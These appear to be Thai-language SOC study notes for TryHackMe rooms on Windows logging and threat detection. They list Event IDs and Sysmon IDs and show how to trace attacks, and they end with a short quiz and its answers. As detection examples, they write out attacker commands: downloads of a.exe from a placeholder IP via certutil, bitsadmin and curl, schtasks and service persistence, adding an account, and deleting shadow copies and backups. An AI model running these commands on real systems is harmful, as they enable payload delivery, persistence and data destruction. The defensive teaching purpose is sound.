# โมดูล 9 — Windows Security Monitoring

log ของ Windows และการตามรอยการโจมตีตั้งแต่เข้าเครื่องจนถึงสร้างผลกระทบ

| # | ห้อง | ระดับ | สิทธิ์ |
|---|---|---|---|
| 9.1 | [Windows Logging for SOC](https://tryhackme.com/room/windowsloggingforsoc) | easy | ฟรี |
| 9.2 | [Windows Threat Detection 1](https://tryhackme.com/room/windowsthreatdetection1) | medium | ฟรี |
| 9.3 | [Windows Threat Detection 2](https://tryhackme.com/room/windowsthreatdetection2) | medium | พรีเมียม |
| 9.4 | [Windows Threat Detection 3](https://tryhackme.com/room/windowsthreatdetection3) | medium | พรีเมียม |

---

## 9.1 Windows Logging for SOC

ไฟล์ log อยู่ที่ `C:\Windows\System32\winevt\Logs\*.evtx` เปิดด้วย Event Viewer ค่าเริ่มต้นไม่ได้บันทึกทุกอย่าง ต้องตั้ง audit policy เพิ่ม

### Security: การยืนยันตัวตน
| Event ID | ความหมาย |
|---|---|
| 4624 | login สำเร็จ |
| 4625 | login ล้มเหลว |
| 4634 / 4647 | logoff |
| 4648 | ใช้ credential ที่ระบุเอง |
| 4672 | ได้สิทธิ์พิเศษ (admin) |

| Logon Type | ความหมาย |
|---|---|
| 2 | นั่งหน้าเครื่อง |
| 3 | ผ่านเครือข่าย (SMB, และ RDP แบบ NLA ในขั้นแรก) |
| 4 / 5 | scheduled task / service |
| 7 | ปลดล็อกจอ |
| 10 | RDP (RemoteInteractive) |

### Security: การจัดการผู้ใช้
| Event ID | ความหมาย |
|---|---|
| 4720 / 4726 | สร้าง / ลบบัญชี |
| 4722 / 4725 | เปิด / ปิดบัญชี |
| 4723 / 4724 | เปลี่ยน / reset รหัสผ่าน |
| 4728 / 4732 / 4756 | เพิ่มเข้า global / local / universal group |
| 4740 | บัญชีถูกล็อก |

อื่น ๆ: **4688** สร้าง process, **4698** สร้าง scheduled task, **1102** ล้าง Security log, **7045** (System log) ติดตั้ง service

### Sysmon
ติดตั้งเพิ่มเอง ให้รายละเอียดกว่ามาก ดูที่ `Applications and Services Logs → Microsoft → Windows → Sysmon → Operational`

| ID | เหตุการณ์ |
|---|---|
| 1 | สร้าง process (command line, hash, parent) |
| 3 | เชื่อมต่อเครือข่าย |
| 8 | CreateRemoteThread |
| 10 | เข้าถึง process อื่น (เช่น LSASS) |
| 11 | สร้างไฟล์ |
| 13 | ตั้งค่า registry |
| 22 | DNS query |

ใช้ **Logon ID** ผูก event ของ session เดียวกัน และ **ProcessGuid / ProcessId** ไล่ process tree

### PowerShell
- **4104** (Script Block Logging) เห็นเนื้อโค้ดจริงแม้ถูก encode
- **4103** (Module Logging)
- ประวัติคำสั่ง: `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 50
```

---

## 9.2 Windows Threat Detection 1 — Initial Access

### ผ่าน RDP
1. 4625 จำนวนมาก (LogonType 3/10) จาก IP ภายนอก
2. ตามด้วย 4624 จาก IP เดียวกัน = เจาะสำเร็จ
3. ใช้ Logon ID ไล่ดูว่าทำอะไรต่อ (Sysmon 1)

ป้องกัน: ไม่เปิด 3389 ออกอินเทอร์เน็ต ใช้ VPN + MFA และ account lockout

### ผ่าน Phishing
สายที่พบบ่อย:
```
browser/outlook ดาวน์โหลด invoice.zip
 → explorer แตกไฟล์
   → invoice.pdf.exe  หรือ  invoice.lnk
     → cmd / powershell → ดาวน์โหลด stage ถัดไป
```
- ระวังนามสกุลซ้อน และไฟล์ `.lnk` ที่ซ่อนคำสั่งไว้ใน Target
- Sysmon 11 เห็นไฟล์ลงใน `Downloads` แล้ว Sysmon 1 เห็นการรัน

### ผ่าน USB
- process รันจาก drive letter อื่น เช่น `E:\`
- parent เป็น `explorer.exe`
- ไฟล์ปลอมเป็นโฟลเดอร์หรือเอกสาร
- ตามด้วยการคัดลอกตัวเองลง `%APPDATA%` และสร้าง persistence

---

## 9.3 Windows Threat Detection 2 — Discovery, Collection, Tool Transfer

### Discovery
หลังเข้าได้ ผู้โจมตีถามว่า "ฉันอยู่ไหน เป็นใคร"

| ถาม | คำสั่ง |
|---|---|
| ผู้ใช้ | `whoami /all`, `net user`, `net localgroup administrators` |
| เครื่อง | `systeminfo`, `hostname`, `tasklist` |
| เครือข่าย | `ipconfig /all`, `netstat -ano`, `arp -a` |
| โดเมน | `net group "Domain Admins" /domain`, `nltest /dclist:` |
| ระบบป้องกัน | `tasklist \| findstr /i defender`, `Get-MpPreference` |

คำสั่งเดี่ยวอาจปกติ แต่ **หลายคำสั่งติดกันในเวลาสั้น** จาก parent แปลกคือสัญญาณ

### Collection
ค้นหาไฟล์สำคัญ (`dir /s *password*`), ข้อมูลใน browser, wallet, แล้วบีบอัดด้วย `7z`, `rar`, `Compress-Archive` ไว้ใน `%TEMP%`

### Ingress Tool Transfer
```
certutil.exe -urlcache -split -f http://<ip>/a.exe a.exe
bitsadmin /transfer j http://<ip>/a.exe C:\Temp\a.exe
powershell -c "Invoke-WebRequest http://<ip>/a.exe -OutFile a.exe"
curl.exe http://<ip>/a.exe -o a.exe
```
จับด้วย Sysmon 1 (command line) + 3 (เครือข่าย) + 11 (ไฟล์ใหม่) + 22 (DNS)

---

## 9.4 Windows Threat Detection 3 — C2, Persistence, Impact

### Command and Control
process แปลกเชื่อมออกเป็นจังหวะ (beacon), domain ใหม่, เครื่องมือ remote access ที่ไม่ได้รับอนุญาต (AnyDesk, ScreenConnect ฯลฯ)

### Persistence
| วิธี | คำสั่งตัวอย่าง | ร่องรอย |
|---|---|---|
| Scheduled task | `schtasks /create /tn Updater /tr C:\Temp\a.exe /sc onlogon` | 4698, Sysmon 1, `C:\Windows\System32\Tasks` |
| Service | `sc create Updater binPath= C:\Temp\a.exe start= auto` | 7045, 4697 |
| Run key | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | Sysmon 13 |
| Startup folder | `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` | Sysmon 11 |
| บัญชีใหม่ | `net user svc P@ss /add` แล้วเพิ่มเข้า admin | 4720, 4732 |

### Impact
ransomware, ขุดเหรียญ, ขโมยข้อมูล สัญญาณก่อนเข้ารหัส:
```
vssadmin delete shadows /all /quiet
wbadmin delete catalog
bcdedit /set {default} recoveryenabled no
```
พบแบบนี้ให้ **escalate ด่วนที่สุดและกักกันเครื่อง**

---

## ทบทวน

1. 4625 หลายร้อยครั้งแล้วตามด้วย 4624 LogonType 10 หมายถึงอะไร
2. Event ไหนเห็นโค้ด PowerShell ที่ถูก encode
3. persistence แบบ service ดูจาก Event ID อะไร

<details><summary>เฉลย</summary>

1. brute force RDP สำเร็จ
2. 4104
3. 7045 (System) หรือ 4697 (Security)

</details>
